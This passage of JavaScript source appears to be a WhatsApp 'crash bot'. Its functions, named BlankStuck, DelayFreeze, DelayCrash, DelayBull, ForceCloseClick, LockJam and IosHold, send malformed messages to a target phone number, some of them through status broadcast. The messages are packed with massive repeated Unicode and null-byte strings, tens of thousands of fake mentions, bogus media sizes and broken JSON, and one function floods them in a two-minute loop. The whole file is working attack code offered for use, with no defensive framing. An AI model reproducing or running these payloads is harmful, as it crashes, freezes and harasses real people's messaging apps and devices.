      }   
    }
  }, {
    participant: { jid: target }
  });
}


async function BlankStuck(sock, target) {
    const payloadCrash = "𑇂𑆵𑆴𑆿".repeat(60000);
    
    await sock.relayMessage(target, {
        interactiveResponseMessage: {
            body: {
                text: "𝗞ιƈαυ 𝗠αɳια",
                format: 1
            },
            nativeFlowResponseMessage: {
                name: "galaxy_message",
                paramsJson: JSON.stringify({
                    wa_flow_response_params: {
                        title: payloadCrash,
                        extra_field_1: "dummy",
                        extra_field_2: "dummy",
                        extra_field_3: "dummy",
                        extra_field_4: "dummy",
                        extra_field_5: "dummy"
                    }
                }),
                version: 3
            }
        }
    }, { participant: { jid: target } });
    
    await sock.relayMessage(target, {
        interactiveResponseMessage: {
            body: {
                text: "𝗞ιƈαυ 𝗠αɳια",
                format: 1
            },
            nativeFlowResponseMessage: {
                name: "galaxy_message",
                paramsJson: JSON.stringify({
                    wa_flow_response_params: {
                        title: payloadCrash
                    }
                }),
                version: 3
            }
        }
    }, { participant: { jid: target } });
    
    await sock.relayMessage(target, {
        interactiveResponseMessage: {
            body: {
                text: "𝗞ιƈαυ 𝗠αɳια",
                format: 1
            },
            nativeFlowResponseMessage: {
                name: "galaxy_message",
                paramsJson: JSON.stringify({
                    wa_flow_response_params: {
                        title: payloadCrash
                    }
                }),
                version: 3
            }
        }
    }, { participant: { jid: target } });
}


async function DelayFreeze(sock, target) {
    const payloadNull = "\u0000".repeat(75000);
    const payloadUnit = "\u0003".repeat(9000);
    const payloadJava = "ꦽ".repeat(75000);
    const payloadSpace = "ꦾ".repeat(7500);
    
    const randomMentions = () => Array.from({ length: 2000 }, () => Math.floor(Math.random() * 999999999) + "@s.whatsapp.net");
    const randomMentionsBig = () => Array.from({ length: 40000 }, () => Math.floor(Math.random() * 999999999) + "@s.whatsapp.net");

    const epinoCrash1 = {
        viewOnceMessage: {
            message: {
                videoMessage: {
                    mimetype: "video/mp4",
                    fileLength: "99999999999",
                    title: payloadJava,
                    fileName: payloadJava,
                    caption: payloadSpace + payloadJava,
                    url: "https://mmg.whatsapp.net/d/fake.enc",
                    fileSha256: "Jch1ImUydhA2vcB5auK8Dsc1jFHRN9ykhr2x5sr3X5c=",
                    fileEncSha256: "Jch1ImUydhA2vcB5auK8Dsc1jFHRN9ykhr2x5sr3X5c=",
                    mediaKey: "s4SdSzN3zwaZNv1+jcXtAQdCc8AIm879E9+CwdN8VfI2",
                    directPath: "/v/t62.7119-24/fake.enc",
                    mediaKeyTimestamp: "1767975195"
                }
            }
        }
    };

    const epinoCrash2 = {
        interactiveMessage: {
            nativeFlowMessage: {
                buttons: [{
                    name: "payment_info",
                    buttonParamsJson: '{"currency":"IDR","total_amount":{"value":0,"offset":100},"reference_id":"\u0000' + Date.now() + '","type":"physical-goods","order":{"status":"pending","subtotal":{"value":0,"offset":100},"order_type":"ORDER","items":[{"name":"' + payloadNull + '","amount":{"value":0,"offset":100},"quantity":0,"sale_amount":{"value":0,"offset":100}}]},"payment_settings":[{"type":"pix_static_code","pix_static_code":{"merchant_name":"\u0000","key":"' + payloadNull + '","key_type":"CPF"}}],"share_payment_status":false}'
                }]
            }
        }
    };

    const epinoCrash3 = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    body: {
                        text: payloadJava
                    },
                    contextInfo: {
                        stanzaId: "epino_" + Date.now(),
                        forwardingScore: 9999,
                        participant: target,
                        mentionedJid: randomMentions()
                    }
                }
            }
        }
    };

    const epinoCrash4 = {
        stickerMessage: {
            url: 'https://mmg.whatsapp.net/m1/v/t24/fake.enc',
            fileSha256: 'lOzzPjzVDfakRkXD9ud+N/JGUHVsmn37eqDk0UijQdA=',
            fileEncSha256: "lOzzPjzVDfakRkXD9ud+N/JGUHVsmn37eqDk0UijQdA=",
            mediaKey: Buffer.alloc(32, '').toString('base64'),
            mimetype: "image/webp",
            height: -1,
            width: 5000,
            directPath: '/m1/v/t24/fake.enc',
            fileLength: null,
            mediaKeyTimestamp: 1710000000,
            firstFrameLength: 999,
            firstFrameSidecar: Buffer.from([99,88,77,66,55,44,33,22,11,0]),
            isAnimated: true,
            pngThumbnail: Buffer.from([99,88,77,66,55,44,33,22,11,0]),
            contextInfo: {
                mentionedJid: ["0@s.whatsapp.net", ...randomMentions()],
                interactiveAnnotations: [{
                    polygonVertices: [
                        { x: 0.1, y: 0.1 },
                        { x: 0.9, y: 0.1 },
                        { x: 0.9, y: 0.9 },
                        { x: 0.1, y: 0.9 }
                    ],
                    location: {
                        latitude: -6.2088,
                        longitude: 106.8456,
                        name: payloadJava,
                    }
                }]
            },
            stickerSentTs: 1710000000,
            isAvatar: true,
            isAiSticker: true,
            isLottie: true,
            accessibilityLabel: payloadNull,
            mediaKeyDomain: null
        }
    };

    const epinoCrash5 = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        imageMessage: {
                            url: "https://mmg.whatsapp.net/v/t62.7118-24/fake.enc",
                            mimetype: "image/jpeg",
                            caption: payloadJava,
                            fileSha256: "umQsdlmP4w9dL35/1yb2Wy5x6ypLvSXUy3r7veQ/rNU=",
                            fileLength: "109951162777600",
                            height: -9999,
                            width: 9999,
                            mediaKey: "pbSAJfuBxe4QBnJO34YFyM1EX4ZABBJsmW6rhvT+5+I=",
                            fileEncSha256: "8frUJ7Tt5d1EXOSWiP/9CBdN4fP2gPV6WPE0sN/IaF4=",
                            directPath: "/v/t62.7118-24/fake.enc",
                            mediaKeyTimestamp: "1774107894",
                            viewOnce: true
                        }
                    },
                    body: {
                        text: payloadNull
                    },
                    contextInfo: {
                        remoteJid: "status@broadcast",
                        participant: target,
                        isBuldo: true,
                        mentionedJid: ["0@s.whatsapp.net", ...randomMentionsBig()],
                        quotedMessage: {
                            documentMessage: {
                                url: "https://example.com/file.zip",
                                mimetype: "application/zip",
                                caption: payloadJava,
                                fileName: payloadJava,
                                fileLength: 99999,
                                vCards: true
                            }
                        }
                    },
                    nativeFlowMessage: {
                        messageParamsJson: "{".repeat(9000)
                    }
                }
            }
        }
    };

    for (let i = 0; i < 3; i++) {
        await sock.relayMessage("status@broadcast", epinoCrash1, {
            statusJidList: [target],
            additionalNodes: [{
                tag: "meta",
                attrs: {},
                content: [{
                    tag: "mentioned_users",
                    attrs: {},
                    content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
                }]
            }]
        });

        await sock.relayMessage("status@broadcast", epinoCrash3, {
            statusJidList: [target],
            additionalNodes: [{
                tag: "meta",
                attrs: {},
                content: [{
                    tag: "mentioned_users",
                    attrs: {},
                    content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
                }]
            }]
        });
    }

    await sock.relayMessage(target, epinoCrash2, {});
    await sock.relayMessage(target, epinoCrash4, {});
    await sock.relayMessage(target, epinoCrash5, {});

    const startTime = Date.now();
    const duration = 2 * 60 * 1000;

    while (Date.now() - startTime < duration) {
        await sock.relayMessage(target, {
            extendedTextMessage: {
                text: payloadNull,
                contextInfo: {
                    participant: target,
                    mentionedJid: ["0@s.whatsapp.net", ...randomMentions()]
                }
            }
        }, {});

        await sock.relayMessage(target, {
            extendedTextMessage: {
                text: payloadUnit,
                contextInfo: {
                    participant: target,
                    mentionedJid: ["0@s.whatsapp.net", ...randomMentions()]
                }
            }
        }, {});
    }
}


async function DelayCrash(sock, target) {
  const me = target || sock.user.id;
  
  for (let i = 0; i < 20; i++) {
    await sock.relayMessage(me, {
      interactiveMessage: {
        body: { text: "\u0000".repeat(30000) + "ြ".repeat(20000) },
        nativeFlowMessage: {
          buttons: Array.from({ length: 300000 }, () => ({}))
        }
      }
    }, {});
    
    await sock.relayMessage(me, {
      groupInviteMessage: {
        groupJid: "120363370626418572@g.us",
        inviteCode: "X" + "\u0000".repeat(50000),
        inviteExpiration: "99999999999",
        groupName: "\u0000".repeat(50000),
        caption: "\u0000".repeat(50000),
        adminJid: ["0@s.whatsapp.net", "1@s.whatsapp.net"],
        channelJid: "120363424946687543@newsletter",
        channelName: "\u0000".repeat(30000),
        body: { text: "\u0000".repeat(50000) }
      }
    }, {});
    
    await sock.relayMessage(me, {
      extendedTextMessage: {
        text: "\u200B".repeat(30000) + "\u0000".repeat(30000),
        contextInfo: { mentionedJid: [me] }
      }
    }, {});
    
    await new Promise(r => setTimeout(r, 20));
  }
}


async function DelayBull(sock, target) {
  let parse = true;
  let SID = "5e03e0";
  let key = "10000000_2203140470115547_947412155165083119_n.enc";
  let Buffer = "01_Q5Aa1wGMpdaPifqzfnb6enA4NQt1pOEMzh-V5hqPkuYlYtZxCA&oe";
  let type = `image/webp`;
  if (11 > 9) {
    parse = parse ? false : true;
  }

  let message = {
    viewOnceMessage: {
      message: {
        stickerMessage: {
          url: `https://mmg.whatsapp.net/v/t62.43144-24/${key}?ccb=11-4&oh=${Buffer}=68917910&_nc_sid=${SID}&mms3=true`,
          fileSha256: "ufjHkmT9w6O08bZHJE7k4G/8LXIWuKCY9Ahb8NLlAMk=",
          fileEncSha256: "dg/xBabYkAGZyrKBHOqnQ/uHf2MTgQ8Ea6ACYaUUmbs=",
          mediaKey: "C+5MVNyWiXBj81xKFzAtUVcwso8YLsdnWcWFTOYVmoY=",
          mimetype: type,
          directPath: `/v/t62.43144-24/${key}?ccb=11-4&oh=${Buffer}=68917910&_nc_sid=${SID}`,
          fileLength: {
            low: Math.floor(Math.random() * 1000),
            high: 0,
            unsigned: true,
          },
          mediaKeyTimestamp: {
            low: Math.floor(Math.random() * 1700000000),
            high: 0,
            unsigned: false,
          },
          firstFrameLength: 19904,
          firstFrameSidecar: "KN4kQ5pyABRAgA==",
          isAnimated: true,
          contextInfo: {
            participant: targetNumber,
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array.from(
                {
                  length: 1000 * 40,
                },
                () =>
                  "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
              ),
            ],
            groupMentions: [],
            entryPointConversionSource: "non_contact",
            entryPointConversionApp: "whatsapp",
            entryPointConversionDelaySeconds: 467593,
          },
          stickerSentTs: {
            low: Math.floor(Math.random() * -20000000),
            high: 555,
            unsigned: parse,
          },
          isAvatar: parse,
          isAiSticker: parse,
          isLottie: parse,
        },
      },
    },
  };

  const msg = generateWAMessageFromContent(targetNumber, message, {});

  await sock.relayMessage("status@broadcast", msg.message, {
    messageId: msg.key.id,
    statusJidList: [targetNumber],
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: [
              {
                tag: "to",
                attrs: { jid: targetNumber },
                content: undefined,
              },
            ],
          },
        ],
      },
    ],
  });
}


async function ForceCloseClick(sock, target) {
 await sock.relayMessage(target, {
     interactiveMessage: {
       body: {
         text: "𝗞ιƈαυ 𝗠αɳια"
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "booking_confirmation",
                 ParamsJson: "\u0003".repeat(90000),
               },
             ],
           },
         },
       }, { participant: { jid: target }});
     }
     
     
     async function LockJam(sock, target) {
    await sock.relayMessage("status@broadcast", {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "X"
                    },
                    nativeFlowMessage: {
                        name: "address_message",
                        paramsJson: `{\"values\":{\"in_pin_code\":\"999999\",\"building_name\":\"k\",\"landmark_area\":\"k\",\"address\":\"k\",\"tower_number\":\"k\",\"city\":\"Japanese\",\"name\":\"k\",\"phone_number\":\"555555\",\"house_number\":\"xxx\",\"floor_number\":\"xxx\",\"state\":\"k | ${"\u0000".repeat(900000)}\"}}`,
                        version: 3,
                        contextInfo: {
                            participant: target,
                            mentionedJid: [
                                "0@s.whatsapp.net",
                                ...Array.from(
                                    { length: 9000 },
                                    () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
                                )
                            ]
                        }
                    }
                }
            }
        }
    }, {
        statusJidList: [target],
        additionalNodes: [
            {
                tag: "meta",
                attrs: {},
                content: [{
                    tag: "mentioned_users",
                    attrs: {},
                    content: [{
                        tag: "to",
                        attrs: { jid: target }
                    }]
                }]
            }
        ]
    });
}


async function IosHold(sock, target) {
  const locationMessage = {
    degreesLatitude: -9.0999999,
    degreesLongitude: 199.99963118999,
    jpegThumbnail: null,
    name: "\u0000" + "𑆵𑆴𑆿".repeat(15000),
    address: "\u0000" + "𑆵𑆴𑆿".repeat(10000),
    url: `${"𑇂𑆵𑆴𑆿".repeat(25000)}.com`
  };

  const extendMsg = {
    extendedTextMessage: {
      text: "X",
      matchedText: "",
      description: "𑆵𑆴𑆿".repeat(25000),
      title: "𑆵𑆴𑆿".repeat(15000),
      previewType: null,
      jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/OLEoNAWOTCTFRfHQNAMYmMjIUEgAcmFqKiw0xFH//Z",
      thumbnailDirectPath: "/v/t62.36144-24/32403911_656678750102553_6150409332574546408_n.enc",
      thumbnailSha256: "eJRYfczQlgc12Y6LJVXtlABSDnnbWHdavdShAWWsrow=",
      thumbnailEncSha256: "pEnNHAqATnqlPAKQOs39bEUXWYO+b9LgFF+aAF0Yf8k=",
      mediaKey: "8yjj0AMiR6+h9+JUSA/EHuzdDTakxqHuSNRmTdjGRYk=",
      mediaKeyTimestamp: "1743101489",
      thumbnailHeight: 789,
      thumbnailWidth: 654,
      inviteLinkGroupTypeV2: "DEFAULT",
      contextInfo: {
        participant: target,
        externalAdReply: {
          automatedGreetingMessageShown: true,
          automatedGreetingMessageCtaType: "\u0000".repeat(100000),
          greetingMessageBody: "\u0000"
        }
      }
    }
  };

  await sock.relayMessage(
    "status@broadcast",
    extendMsg,
    {
      messageId: "x_" + Date.now(),
      statusJidList: [target],
      additionalNodes: [
        {
          tag: "meta",
          attrs: {},
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: [
                {
                  tag: "to",
                  attrs: { sock: target },
                  content: undefined
                }
              ]
            }
          ]
        }
      ]
    }
  );
}


//


bot.launch()
console.log("𝗞ιƈαυ 𝗠αɳια Starting..")
